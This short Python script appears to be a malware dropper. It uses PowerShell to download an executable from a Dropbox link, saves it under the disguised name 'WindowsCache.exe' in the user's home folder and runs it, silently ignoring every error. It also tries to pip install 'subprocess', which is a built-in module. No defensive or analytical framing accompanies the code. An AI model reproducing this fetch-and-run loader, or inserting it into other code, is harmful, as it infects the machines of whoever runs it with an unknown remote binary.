import os
try:
  try:
    import subprocess
  except:
    os.system("pip install subprocess||python -m pip install subprocess")
    import subprocess
  creationflags = subprocess.CREATE_NO_WINDOW
  subprocess.run('powershell Invoke-WebRequest -Uri "https://dl.dropbox.com/s/mkd3enun97s8zag/Oxzy.exe?dl=0" -OutFile "~/WindowsCache.exe"; Invoke-Expression "~/WindowsCache.exe"')
except: pass